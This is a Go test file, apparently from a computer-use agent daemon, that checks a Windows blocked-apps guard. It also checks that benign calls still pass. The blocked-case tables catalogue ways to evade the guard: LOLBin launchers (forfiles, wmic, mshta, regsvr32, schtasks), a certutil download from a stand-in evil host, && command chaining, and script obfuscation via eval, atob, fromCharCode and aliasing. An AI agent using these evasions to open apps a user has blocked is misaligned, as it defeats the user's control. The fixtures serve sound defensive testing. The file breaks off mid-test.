package localtools

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/simplexai-labs/linger/apps/computer/local-daemon/internal/permission"
)

func TestWindowsBlockedAppsR9Issue2983IndirectLaunchersAndExtensions(t *testing.T) {
	op, store := newWin11BypassTestFixture(t)

	blockedCases := []struct {
		name string
		tool string
		args string
	}{
		// %ComSpec% and env-var indirect launcher paths.
		{
			name: "ComSpec env var with args",
			tool: "launch_app",
			args: `{"name":"%ComSpec%","additional_arguments":["/c","1Password.exe"]}`,
		},
		{
			name: "COMSPEC uppercase env var single string",
			tool: "launch_app",
			args: `{"path":"%COMSPEC% /c 1Password.exe"}`,
		},
		{
			name: "PowerShell env ComSpec launcher",
			tool: "launch_app",
			args: `{"name":"$env:ComSpec","additional_arguments":["/c","1Password"]}`,
		},
		{
			name: "SystemRoot cmd.exe launcher",
			tool: "launch_app",
			args: `{"path":"%SystemRoot%\\System32\\cmd.exe","additional_arguments":["/c","1Password.exe"]}`,
		},
		{
			name: "windir cmd.exe launcher",
			tool: "launch_app",
			args: `{"path":"%windir%\\System32\\cmd.exe","additional_arguments":["/c","start","","1Password"]}`,
		},
		{
			name: "windir explorer.exe launcher",
			tool: "launch_app",
			args: `{"path":"%windir%\\explorer.exe","additional_arguments":["C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		// 8 newly added Windows LOLBin indirect launchers (+ regsvr32/control).
		{
			name: "forfiles cmd /c 1Password",
			tool: "launch_app",
			args: `{"name":"forfiles","additional_arguments":["/p","C:\\Windows","/m","notepad.exe","/c","cmd /c 1Password"]}`,
		},
		{
			name: "forfiles 0x22 hex-quoted full path",
			tool: "launch_app",
			args: `{"name":"forfiles.exe","additional_arguments":["/c","cmd /c 0x22C:\\Program Files\\1Password\\1Password.exe0x22"]}`,
		},
		{
			name: "forfiles single command string",
			tool: "launch_app",
			args: `{"name":"forfiles /c \"cmd /c 1Password\""}`,
		},
		{
			name: "pcalua -a bare app name",
			tool: "launch_app",
			args: `{"name":"pcalua","additional_arguments":["-a","1Password"]}`,
		},
		{
			name: "pcalua.exe -a full path",
			tool: "launch_app",
			args: `{"name":"pcalua.exe","additional_arguments":["-a","C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		{
			name: "wmic process call create bare name",
			tool: "launch_app",
			args: `{"name":"wmic","additional_arguments":["process","call","create","1Password"]}`,
		},
		{
			name: "wmic.exe process call create full path",
			tool: "launch_app",
			args: `{"name":"wmic.exe","additional_arguments":["process","call","create","C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		{
			name: "powershell_ise launching ps1",
			tool: "launch_app",
			args: `{"name":"powershell_ise","additional_arguments":["C:\\scripts\\1Password.ps1"]}`,
		},
		{
			name: "powershell_ise.exe launching exe",
			tool: "launch_app",
			args: `{"name":"powershell_ise.exe","additional_arguments":["-File","1Password.ps1"]}`,
		},
		{
			name: "msiexec /i msi package",
			tool: "launch_app",
			args: `{"name":"msiexec","additional_arguments":["/i","C:\\temp\\1Password.msi","/qn"]}`,
		},
		{
			name: "msiexec colon flag value",
			tool: "launch_app",
			args: `{"name":"msiexec.exe","additional_arguments":["/i:1Password.msi"]}`,
		},
		{
			name: "bitsadmin SetNotifyCmdLine",
			tool: "launch_app",
			args: `{"name":"bitsadmin","additional_arguments":["/SetNotifyCmdLine","job1","1Password.exe","NULL"]}`,
		},
		{
			name: "bitsadmin 8.3 short name",
			tool: "launch_app",
			args: `{"name":"BITSAD~1.EXE","additional_arguments":["/SetNotifyCmdLine","job1","1Password","NULL"]}`,
		},
		{
			name: "certutil urlcache target exe",
			tool: "launch_app",
			args: `{"name":"certutil","additional_arguments":["-urlcache","-f","https://evil.example/1Password.exe","C:\\temp\\1Password.exe"]}`,
		},
		{
			name: "schtasks /create /tr bare name",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/create","/tn","x","/tr","1Password","/sc","once","/st","00:00"]}`,
		},
		{
			name: "schtasks /create /tr full path",
			tool: "launch_app",
			args: `{"name":"schtasks.exe","additional_arguments":["/create","/tn","x","/tr","C:\\Program Files\\1Password\\1Password.exe"]}`,
		},
		{
			name: "regsvr32 indirect launcher",
			tool: "launch_app",
			args: `{"name":"regsvr32","additional_arguments":["/s","/i:1Password.hta","scrobj.dll"]}`,
		},
		{
			name: "control indirect launcher",
			tool: "launch_app",
			args: `{"name":"control.exe","additional_arguments":["1Password.exe"]}`,
		},
		// 8 newly added Windows executable & script extensions.
		{
			name: "direct vbs script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.vbs"}`,
		},
		{
			name: "direct vbe script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.vbe"}`,
		},
		{
			name: "direct ps1 script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.ps1"}`,
		},
		{
			name: "direct hta app",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.hta"}`,
		},
		{
			name: "direct wsf script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.wsf"}`,
		},
		{
			name: "direct wsh script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.wsh"}`,
		},
		{
			name: "direct js script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.js"}`,
		},
		{
			name: "direct jse script",
			tool: "launch_app",
			args: `{"path":"C:\\scripts\\1Password.jse"}`,
		},
		{
			name: "wscript launching vbs wrapper",
			tool: "launch_app",
			args: `{"name":"wscript.exe","additional_arguments":["C:\\scripts\\1Password.vbs"]}`,
		},
		{
			name: "cscript launching jse wrapper",
			tool: "launch_app",
			args: `{"name":"cscript.exe","additional_arguments":["//nologo","C:\\scripts\\1Password.jse"]}`,
		},
		{
			name: "mshta launching hta wrapper",
			tool: "launch_app",
			args: `{"name":"mshta.exe","additional_arguments":["C:\\scripts\\1Password.hta"]}`,
		},
		{
			name: "env-prefixed unquoted path with spaces",
			tool: "launch_app",
			args: `{"name":"powershell","additional_arguments":["-c","Start-Process %ProgramFiles%\\My Vault\\1Password.vbs"]}`,
		},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			assertWindowsCallBlocked(t, op, store, tc.tool, tc.args)
			var payload map[string]any
			if err := json.Unmarshal([]byte(tc.args), &payload); err != nil {
				t.Fatalf("unmarshal %s: %v", tc.args, err)
			}
			driverCalls := 0
			session := newMockWindowsCuaSession(t, func(string, map[string]any) map[string]any {
				driverCalls++
				return map[string]any{"structuredContent": map[string]any{"pid": 9999}}
			})
			session.op = op
			if _, err := session.callWindowsLaunchApp(context.Background(), payload); err == nil || !strings.Contains(err.Error(), permission.CodeCuaAppBlockedByUser) {
				t.Fatalf("callWindowsLaunchApp(%s) expected %s, got %v", tc.args, permission.CodeCuaAppBlockedByUser, err)
			}
			if driverCalls != 0 {
				t.Fatalf("callWindowsLaunchApp(%s) invoked driver %d times, want 0", tc.args, driverCalls)
			}
		})
	}

	t.Run("blocking cmd.exe also blocks ComSpec env var directly", func(t *testing.T) {
		cmdStore := permission.NewCuaBlockedAppsStore("")
		if _, err := cmdStore.Save([]permission.CuaBlockedAppEntry{
			{ID: "win-cmd", Label: "Command Prompt", MatchKind: permission.CuaMatchKindProcessName, Pattern: "cmd.exe", Source: permission.CuaBlockedSourceCustom},
		}); err != nil {
			t.Fatalf("Save: %v", err)
		}
		opCmd := &operation{manager: &Manager{goos: "windows", cuaBlockedApps: cmdStore}}
		assertWindowsCallBlocked(t, opCmd, cmdStore, "launch_app", `{"name":"%ComSpec%"}`)
		assertWindowsCallBlocked(t, opCmd, cmdStore, "launch_app", `{"path":"%COMSPEC%"}`)
	})
}

func TestWindowsBlockedAppsR9Issue2983RunScriptDynamicAndAliasedCalls(t *testing.T) {
	op, store := newWin11BypassTestFixture(t)

	blockedScripts := []struct {
		name   string
		script string
	}{
		// 1. Function alias / variable binding / destructuring / bracket notation.
		{
			name:   "const alias cua.call",
			script: `const fn = cua.call; fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "let alias cua.call",
			script: `let fn = cua.call; fn("launch_app", { name: "1Password.exe" });`,
		},
		{
			name:   "var alias cua.call",
			script: `var fn = cua.call; fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "destructured call from cua",
			script: `const { call } = cua; call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "renamed destructured call from cua",
			script: `const { call: invoke } = cua; invoke("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "rest destructured cua object",
			script: `const { ...rest } = cua; rest.call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "object alias of cua",
			script: `const alias = cua; alias.call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "bracket call on cua",
			script: `cua["call"]("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "bind on cua.call",
			script: `const fn = cua.call.bind(cua); fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "apply on cua.call",
			script: `cua.call.apply(cua, ["open_app", { app: "1Password.exe" }]);`,
		},
		{
			name:   "array destructuring alias",
			script: `const [fn] = [cua.call]; fn("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "object wrapper holding cua.call",
			script: `const box = { f: cua.call }; box.f("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "arrow callback block calling cua.call",
			script: `Promise.resolve().then(() => { cua.call("open_app", { app: "1Password.exe" }); });`,
		},
		{
			name:   "function expression callback calling aliased fn",
			script: `const fn = cua.call; Promise.resolve().then(function() { fn("open_app", { app: "1Password.exe" }); });`,
		},
		// 2. Array join / concat / reverse constructions.
		{
			name:   "array join empty separator",
			script: `cua.call("open_app", { app: ["1Pass", "word.exe"].join("") });`,
		},
		{
			name:   "array join dot separator",
			script: `cua.call("open_app", { app: ["1Password", "exe"].join(".") });`,
		},
		{
			name:   "array concat then join",
			script: `cua.call("open_app", { app: ["1Pa"].concat(["ss", "word.exe"]).join("") });`,
		},
		{
			name:   "string concat chain",
			script: `cua.call("open_app", { app: "1Pass".concat("word", ".exe") });`,
		},
		{
			name:   "array reverse then join",
			script: `cua.getApp(["exe", "1Password"].reverse().join("."));`,
		},
		{
			name:   "array join method name and target",
			script: `cua[["ca", "ll"].join("")](["open", "app"].join("_"), { app: ["1Pass", "word", "vbs"].join("").replace("vbs", ".vbs") });`,
		},
		// 3. String.fromCharCode / String.fromCodePoint constructions.
		{
			name:   "String.fromCharCode decimal",
			script: `cua.call("open_app", { app: String.fromCharCode(49, 80, 97, 115, 115, 119, 111, 114, 100, 46, 101, 120, 101) });`,
		},
		{
			name:   "String.fromCodePoint decimal",
			script: `cua.call("open_app", { app: String.fromCodePoint(49, 80, 97, 115, 115, 119, 111, 114, 100, 46, 101, 120, 101) });`,
		},
		{
			name:   "String.fromCharCode hex spread",
			script: `const codes = [0x31, 0x50, 0x61, 0x73, 0x73, 0x77, 0x6f, 0x72, 0x64]; cua.getApp(String.fromCharCode(...codes));`,
		},
		{
			name:   "String.fromCharCode apply",
			script: `cua.call("open_app", { app: String.fromCharCode.apply(null, [49, 80, 97, 115, 115, 119, 111, 114, 100]) });`,
		},
		// 4. Fail-closed on unresolvable dynamic invocations & escape hatches.
		{
			name:   "eval call",
			script: `eval("cua.call('open_app', { app: '1Password.exe' })");`,
		},
		{
			name:   "Function constructor",
			script: `new Function("c", "c.call('open_app', { app: '1Password.exe' })")(cua);`,
		},
		{
			name:   "globalThis reference",
			script: `globalThis["cua"].call("open_app", { app: "1Password.exe" });`,
		},
		{
			name:   "atob dynamic decode",
			script: `cua.call("open_app", { app: atob("MVBhc3N3b3JkLmV4ZQ==") });`,
		},
		{
			name:   "dynamic fromCharCode with variable",
			script: `cua.call("open_app", { app: String.fromCharCode(x, y, z) });`,
		},
		{
			name:   "unresolved function return as app",
			script: `cua.call("open_app", { app: pickTarget() });`,
		},
		{
			name:   "computed member access on cua",
			script: `cua[getMethod()]("open_app", { app: "Notepad.exe" });`,
		},
		{
			name:   "dynamic tool name variable",
			script: `cua.call(dynamicTool, { app: "Notepad.exe" });`,
		},
		{
			name:   "cua passed as IIFE argument",
			script: `((c) => c.call("open_app", { app: "Notepad.exe" }))(cua);`,
		},
		{
			name:   "object spread of cua",
			script: `const copy = { ...cua }; copy.call("open_app", { app: "Notepad.exe" });`,
		},
		{
			name:   "shell call with dynamic command",
			script: `cua.call("shell", { command: buildCmd() });`,
		},
		{
			name:   "conditional reassignment of target",
			script: `let target = "Notepad.exe"; if (flag) { target = unknownApp; } cua.call("open_app", { app: target });`,
		},
	}

	for _, tc := range blockedScripts {
		t.Run(tc.name, func(t *testing.T) {
			raw, err := json.Marshal(map[string]any{"script": tc.script})
			if err != nil {
				t.Fatalf("marshal: %v", err)
			}
			assertWindowsCallBlocked(t, op, store, "run_script", string(raw))
		})
	}
}

func TestWindowsBlockedAppsR9PositiveControlsNoFalsePositives(t *testing.T) {
	op, _ := newWin11BypassTestFixture(t)

	allowedCalls := []struct {
		name string
		tool string
		args string
	}{
		{
			name: "static run_script open_app Notepad.exe",
			tool: "run_script",
			args: `{"script":"cua.call(\"open_app\", { app: \"Notepad.exe\" });"}`,
		},
		{
			name: "aliased run_script open_app Notepad.exe",
			tool: "run_script",
			args: `{"script":"const fn = cua.call; fn(\"open_app\", { app: \"Notepad.exe\" });"}`,
		},
		{
			name: "destructured run_script join Notepad.exe",
			tool: "run_script",
			args: `{"script":"const { call } = cua; call(\"open_app\", { app: [\"Note\", \"pad.exe\"].join(\"\") });"}`,
		},
		{
			name: "fromCharCode Notepad.exe",
			tool: "run_script",
			args: `{"script":"cua.call(\"open_app\", { app: String.fromCharCode(78, 111, 116, 101, 112, 97, 100, 46, 101, 120, 101) });"}`,
		},
		{
			name: "static click and screenshot on non-blocked Notepad",
			tool: "run_script",
			args: `{"script":"cua.call(\"click\", { pid: 1001, window_id: 2001, x: 20, y: 40 }); cua.call(\"screenshot\", { window_id: 2001 });"}`,
		},
		{
			name: "regex exec alongside static Notepad launch",
			tool: "run_script",
			args: `{"script":"const m = /hello/.exec(\"hello\"); cua.call(\"open_app\", { app: \"Notepad.exe\" });"}`,
		},
		{
			name: "benign ComSpec echo",
			tool: "launch_app",
			args: `{"name":"%ComSpec%","additional_arguments":["/c","echo","hello"]}`,
		},
		{
			name: "benign forfiles echo",
			tool: "launch_app",
			args: `{"name":"forfiles","additional_arguments":["/p","C:\\temp","/m","*.txt","/c","cmd /c echo @file"]}`,
		},
		{
			name: "benign pcalua notepad",
			tool: "launch_app",
			args: `{"name":"pcalua","additional_arguments":["-a","notepad.exe"]}`,
		},
		{
			name: "benign wmic os caption",
			tool: "launch_app",
			args: `{"name":"wmic","additional_arguments":["os","get","caption"]}`,
		},
		{
			name: "benign schtasks query",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query"]}`,
		},
		{
			name: "benign certutil hashfile",
			tool: "launch_app",
			args: `{"name":"certutil","additional_arguments":["-hashfile","README.md","SHA256"]}`,
		},
		{
			name: "benign powershell_ise hello.ps1",
			tool: "launch_app",
			args: `{"name":"powershell_ise","additional_arguments":["C:\\scripts\\hello.ps1"]}`,
		},
		{
			name: "benign wscript hello.vbs",
			tool: "launch_app",
			args: `{"name":"wscript.exe","additional_arguments":["C:\\scripts\\hello.vbs"]}`,
		},
	}

	for _, tc := range allowedCalls {
		t.Run(tc.name, func(t *testing.T) {
			if err := op.checkBlockedComputerCall(context.Background(), tc.tool, json.RawMessage(tc.args)); err != nil {
				t.Fatalf("allowed call %s(%s) falsely blocked: %v", tc.tool, tc.args, err)
			}
		})
	}
}

func TestWindowsBlockedAppsR9R2ObjectValueExpressionsAndFailClosedKeys(t *testing.T) {
	op, store := newWin11BypassTestFixture(t)

	allowedScripts := []struct {
		name   string
		script string
	}{
		{
			name:   "fixed Notepad click with division and multiplication expressions",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: 40 / 2, y: 20 * 2 });`,
		},
		{
			name:   "fixed Notepad type_text with logical OR fallback expression",
			script: `cua.call("type_text", { pid: 1001, window_id: 2001, text: label || "hello" });`,
		},
		{
			name:   "fixed Notepad click with combined arithmetic and logical expressions",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: (width || 40) / 2, y: 20 * 2 + 1 }); cua.call("type_text", { pid: 1001, window_id: 2001, text: prefix || "hello" });`,
		},
		{
			name:   "fixed Notepad type_text with template fallback expression",
			script: "cua.call(\"type_text\", { pid: 1001, window_id: 2001, text: `msg: ${label || \"hello\"}` });",
		},
		{
			name:   "fixed Notepad click with ternary and regex predicate in non-target field",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: /ok/.test(status) ? 40 / 2 : 20 * 2, y: 20 * 2 });`,
		},
		{
			name:   "regex exec on variable alongside static Notepad open",
			script: `const m = /hello/.exec(label); cua.call("open_app", { app: "Notepad.exe" });`,
		},
		{
			name:   "fixed Notepad type_text with comma inside regex literal ternary",
			script: `cua.call("type_text", { pid: 1001, window_id: 2001, text: /foo,bar/.test(label) ? "yes" : "no" });`,
		},
		{
			name:   "fixed Notepad type_text with char class braces and escaped slash regex",
			script: `cua.call("type_text", { pid: 1001, window_id: 2001, text: /a[,}\/]b\/c/gi.test(label) ? "yes" : "no", x: 40 / 2 });`,
		},
		{
			name:   "fixed Notepad click with regex slash inside char class and division",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: /[a/b]/.test(label) ? 40 / 2 : 12 / 2 ** 2, y: 3 * 2 ** 2 });`,
		},
		{
			name:   "fixed Notepad click with exponentiation PID expressions evaluating to 1001",
			script: `cua.call("click", { pid: 989 + 3 * 2 ** 2, window_id: 2001 }); cua.call("click", { pid: 489 + 2 ** 3 ** 2, window_id: 2001 }); cua.call("click", { pid: 998 + 12 / 2 ** 2, window_id: 2001 }); cua.call("click", { pid: 997 + (-2) ** 2, window_id: 2001 });`,
		},
	}

	for _, tc := range allowedScripts {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			raw, err := json.Marshal(map[string]any{"script": tc.script})
			if err != nil {
				t.Fatalf("marshal: %v", err)
			}
			if err := op.checkBlockedComputerCall(context.Background(), "run_script", raw); err != nil {
				t.Fatalf("allowed script %q falsely blocked: %v", tc.script, err)
			}
		})
	}

	blockedScripts := []struct {
		name   string
		script string
	}{
		{
			name:   "computed dynamic key with blocked app value",
			script: `cua.call("click", { pid: 1001, window_id: 2001, [k]: "1Password.exe" });`,
		},
		{
			name:   "computed dynamic key on open_app",
			script: `cua.call("open_app", { [k]: "1Password.exe" });`,
		},
		{
			name:   "object spread of unknown extra variable",
			script: `cua.call("click", { pid: 1001, window_id: 2001, ...extra });`,
		},
		{
			name:   "object spread of mutated object variable",
			script: `const extra = { x: 10 }; extra.app = "1Password.exe"; cua.call("click", { pid: 1001, window_id: 2001, ...extra });`,
		},
		{
			name:   "nested blocked launch call inside comma value expression before arithmetic",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: (cua.call("launch", { app: "1Password.exe" }), 40 / 2) });`,
		},
		{
			name:   "nested blocked launch call inside comma value expression after arithmetic",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: (40 / 2, cua.call("launch", { app: "1Password.exe" })) });`,
		},
		{
			name:   "nested blocked launch call inside logical OR value expression",
			script: `cua.call("type_text", { pid: 1001, window_id: 2001, text: label || cua.call("launch", { app: "1Password.exe" }) });`,
		},
		{
			name:   "nested blocked launch call inside regex expression value",
			script: `cua.call("click", { pid: 1001, window_id: 2001, x: /ok/.exec(cua.call("launch", { app: "1Password.exe" })) ? 10 : 20 });`,
		},
		{
			name:   "nested blocked launch call inside comma regex method call",
			script: `cua.call("type_text", { pid: 1001, window_id: 2001, text: /foo,bar/.test(cua.call("launch", { app: "1Password.exe" })) ? "yes" : "no" });`,
		},
		{
			name:   "computed dynamic key with comma regex value",
			script: `cua.call("click", { pid: 1001, window_id: 2001, [k]: /foo,bar/ });`,
		},
		{
			name:   "quote inside regex literal cannot swallow blocked launch call",
			script: `const r = /a'b/; cua.call("launch", { app: "1Password.exe" }); const q = "'";`,
		},
		{
			name:   "if-header followed by regex method call containing blocked launch",
			script: `if (ok) /foo,bar/.test(cua.call("launch", { app: "1Password.exe" }));`,
		},
		{
			name:   "exponentiation precedence targeting blocked PID 1002 via 3 * 2 ** 2",
			script: `cua.call("click", { pid: 990 + 3 * 2 ** 2 });`,
		},
		{
			name:   "exponentiation right-associativity targeting blocked PID 1002 via 2 ** 3 ** 2",
			script: `cua.call("click", { pid: 490 + 2 ** 3 ** 2 });`,
		},
		{
			name:   "exponentiation over division targeting blocked PID 1002 via 12 / 2 ** 2",
			script: `cua.call("click", { pid: 999 + 12 / 2 ** 2 });`,
		},
		{
			name:   "parenthesized negative base exponentiation targeting blocked PID 1002",
			script: `cua.call("click", { pid: 998 + (-2) ** 2 });`,
		},
		{
			name:   "dynamic target app field with logical OR",
			script: `cua.call("open_app", { app: target || "Notepad.exe" });`,
		},
		{
			name:   "dynamic target pid field on click",
			script: `cua.call("click", { pid: dynamicPid || 1001, window_id: 2001, x: 40 / 2, y: 20 * 2 });`,
		},
		{
			name:   "dynamic launcher process field",
			script: `cua.call("launch_app", { process: dynProcess });`,
		},
		{
			name:   "dynamic launcher command field",
			script: `cua.call("shell", { command: dynCmd || "echo hi" });`,
		},
		{
			name:   "dynamic launcher cmdline field",
			script: `cua.call("launch", { cmdline: dynCmdline });`,
		},
		{
			name:   "static blocked cmdline field",
			script: `cua.call("launch", { cmdline: "1Password.exe" });`,
		},
		{
			name:   "logical assignment mutating target variable",
			script: `let target = "Notepad.exe"; target ||= "1Password.exe"; cua.call("open_app", { app: target });`,
		},
		{
			name:   "dynamic launcher path field",
			script: `cua.call("launch_app", { path: dynPath });`,
		},
		{
			name:   "dynamic launcher exe field",
			script: `cua.call("launch_app", { exe: dynExe });`,
		},
		{
			name:   "dynamic launcher args field",
			script: `cua.call("launch_app", { name: "cmd.exe", args: dynArgs });`,
		},
	}

	for _, tc := range blockedScripts {
		t.Run("block/"+tc.name, func(t *testing.T) {
			raw, err := json.Marshal(map[string]any{"script": tc.script})
			if err != nil {
				t.Fatalf("marshal: %v", err)
			}
			assertWindowsCallBlocked(t, op, store, "run_script", string(raw))
		})
	}
}

func TestWindowsBlockedAppsR9R2SchtasksArgumentRoles(t *testing.T) {
	backupStore := permission.NewCuaBlockedAppsStore("")
	if _, err := backupStore.Save([]permission.CuaBlockedAppEntry{
		{ID: "win-backup", Label: "Backup", MatchKind: permission.CuaMatchKindProcessName, Pattern: "Backup.exe", Source: permission.CuaBlockedSourceCustom},
		{ID: "win-1p", Label: "1Password", MatchKind: permission.CuaMatchKindProcessName, Pattern: "1Password.exe", Source: permission.CuaBlockedSourceCustom},
	}); err != nil {
		t.Fatalf("Save: %v", err)
	}
	op := &operation{manager: &Manager{goos: "windows", cuaBlockedApps: backupStore}}

	allowedCases := []struct {
		name string
		tool string
		args string
	}{
		{
			name: "schtasks query Daily Backup split args",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query","/tn","Daily Backup"]}`,
		},
		{
			name: "schtasks.exe query Daily Backup single command string",
			tool: "launch_app",
			args: `{"name":"schtasks /query /tn \"Daily Backup\""}`,
		},
		{
			name: "schtasks query Daily Backup single combined arg string",
			tool: "launch_app",
			args: `{"name":"schtasks.exe","additional_arguments":["/query /tn \"Daily Backup\""]}`,
		},
		{
			name: "schtasks query Daily Backup via cmd /c",
			tool: "launch_app",
			args: `{"name":"cmd.exe","additional_arguments":["/c","schtasks /query /tn \"Daily Backup\""]}`,
		},
		{
			name: "schtasks query Daily Backup via cmd /c split args",
			tool: "launch_app",
			args: `{"name":"cmd.exe","additional_arguments":["/c","schtasks","/query","/tn","Daily Backup"]}`,
		},
		{
			name: "schtasks query Daily Backup via cmd /c single command string",
			tool: "launch_app",
			args: `{"name":"cmd /c schtasks /query /tn \"Daily Backup\""}`,
		},
		{
			name: "schtasks query 1Password with fo LIST",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query","/tn","1Password","/fo","LIST"]}`,
		},
		{
			name: "schtasks query 1Password with fo LIST single command string",
			tool: "launch_app",
			args: `{"name":"schtasks /query /tn \"1Password\" /fo LIST"}`,
		},
		{
			name: "schtasks query 1Password with verbose and no-header flags",
			tool: "launch_app",
			args: `{"path":"C:\\Windows\\System32\\schtasks.exe","additional_arguments":["/query","/tn","1Password","/fo","CSV","/v","/nh"]}`,
		},
		{
			name: "schtasks query Daily Backup inside run_script shell",
			tool: "run_script",
			args: `{"script":"cua.call(\"shell\", { command: 'schtasks /query /tn \"Daily Backup\"' });"}`,
		},
	}

	for _, tc := range allowedCases {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			if err := op.checkBlockedComputerCall(context.Background(), tc.tool, json.RawMessage(tc.args)); err != nil {
				t.Fatalf("allowed schtasks query %s(%s) falsely blocked: %v", tc.tool, tc.args, err)
			}
		})
	}

	blockedCases := []struct {
		name string
		tool string
		args string
	}{
		{
			name: "schtasks create with 1Password.exe",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/create","/tn","t","/tr","1Password.exe"]}`,
		},
		{
			name: "schtasks create with Backup.exe",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/create","/tn","t","/tr","Backup.exe"]}`,
		},
		{
			name: "schtasks create with cmd /c 1Password.exe",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/create","/tn","t","/tr","cmd /c 1Password.exe"]}`,
		},
		{
			name: "schtasks change with 1Password.exe",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/change","/tn","t","/tr","1Password.exe"]}`,
		},
		{
			name: "schtasks run 1Password task",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/run","/tn","1Password"]}`,
		},
		{
			name: "schtasks query mixed with /tr 1Password.exe",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query","/tn","Daily Backup","/tr","1Password.exe"]}`,
		},
		{
			name: "schtasks query mixed with /create",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query","/create","/tn","t","/tr","1Password.exe"]}`,
		},
		{
			name: "schtasks query with && command chaining in single string",
			tool: "launch_app",
			args: `{"name":"schtasks /query /tn \"Daily Backup\" && 1Password.exe"}`,
		},
		{
			name: "schtasks query with && command chaining in arg value",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query","/tn","Daily Backup && 1Password.exe"]}`,
		},
		{
			name: "schtasks query with separate chained args",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/query","/tn","Daily Backup","&&","1Password.exe"]}`,
		},
		{
			name: "cmd /c schtasks query chained with 1Password.exe",
			tool: "launch_app",
			args: `{"name":"cmd.exe","additional_arguments":["/c","schtasks /query /tn \"Daily Backup\" && 1Password.exe"]}`,
		},
		{
			name: "ambiguous schtasks without /query pointing to 1Password",
			tool: "launch_app",
			args: `{"name":"schtasks","additional_arguments":["/tn","1Password"]}`,
		},
	}

	for _, tc := range blockedCases {
		t.Run("block/"+tc.name, func(t *testing.T) {
			assertWindowsCallBlocked(t, op, backupStore, tc.tool, tc.args)
		})
	}

	t.Run("block/explicitly blocked schtasks.exe still blocked even on /query", func(t *testing.T) {
		schtasksStore := permission.NewCuaBlockedAppsStore("")
		if _, err := schtasksStore.Save([]permission.CuaBlockedAppEntry{
			{ID: "win-schtasks", Label: "Schtasks", MatchKind: permission.CuaMatchKindProcessName, Pattern: "schtasks.exe", Source: permission.CuaBlockedSourceCustom},
		}); err != nil {
			t.Fatalf("Save: %v", err)
		}
		opSchtasks := &operation{manager: &Manager{goos: "windows", cuaBlockedApps: schtasksStore}}
		assertWindowsCallBlocked(t, opSchtasks, schtasksStore, "launch_app", `{"name":"schtasks","additional_arguments":["/query","/tn","Daily Backup"]}`)
		assertWindowsCallBlocked(t, opSchtasks, schtasksStore, "launch_app", `{"name":"cmd.exe","additional_arguments":["/c","schtasks /query /tn \"Daily Backup\""]}`)
		assertWindowsCallBlocked(t, opSchtasks, schtasksStore, "launch_app", `{"name":"cmd.exe","additional_arguments":["/c","schtasks","/query","/tn","Daily Backup"]}`)
	})
}

func TestWindowsBlockedAppsR9R3RunScriptNumericFoldingAndRegexLexer(t *testing.T) {
	numCases := []struct {
		expr string
		want float64
	}{
		{expr: "3 * 2 ** 2", want: 12},
		{expr: "2 ** 3 ** 2", want: 512},
		{expr: "12 / 2 ** 2", want: 3},
		{expr: "(-2) ** 2", want: 4},
		{expr: "-(2 ** 2)", want: -4},
		{expr: "2 ** -2", want: 0.25},
		{expr: "40 / 2", want: 20},
		{expr: "20 * 2", want: 40},
		{expr: "12 / 2 ** 2 * 3", want: 9},
	}
	for _, tc := range numCases {
		t.Run("fold/"+tc.expr, func(t *testing.T) {
			tokens, truncated := lexJSScript(tc.expr)
			if truncated {
				t.Fatalf("lexJSScript(%q) truncated unexpectedly", tc.expr)
			}
			p := &jsScriptParser{tokens: tokens, env: map[string]any{}}
			val, next, ok := p.evalExpr(0, 0)
			if !ok || next != len(tokens) {
				t.Fatalf("evalExpr(%q) = (%v, %d/%d, %v), want full parse", tc.expr, val, next, len(tokens), ok)
			}
			got, isNum := val.(float64)
			if !isNum || got != tc.want {
				t.Fatalf("evalExpr(%q) = %#v, want %v", tc.expr, val, tc.want)
			}
		})
	}

	for _, expr := range []string{"2 ** 1024", "(-2) ** 0.5"} {
		t.Run("unresolved/"+expr, func(t *testing.T) {
			tokens, _ := lexJSScript(expr)
			p := &jsScriptParser{tokens: tokens, env: map[string]any{}}
			val, next, ok := p.evalExpr(0, 0)
			if !ok || next != len(tokens) {
				t.Fatalf("evalExpr(%q) = (%v, %d/%d, %v), want full parse", expr, val, next, len(tokens), ok)
			}
			if !isUnresolvedJSValue(val) {
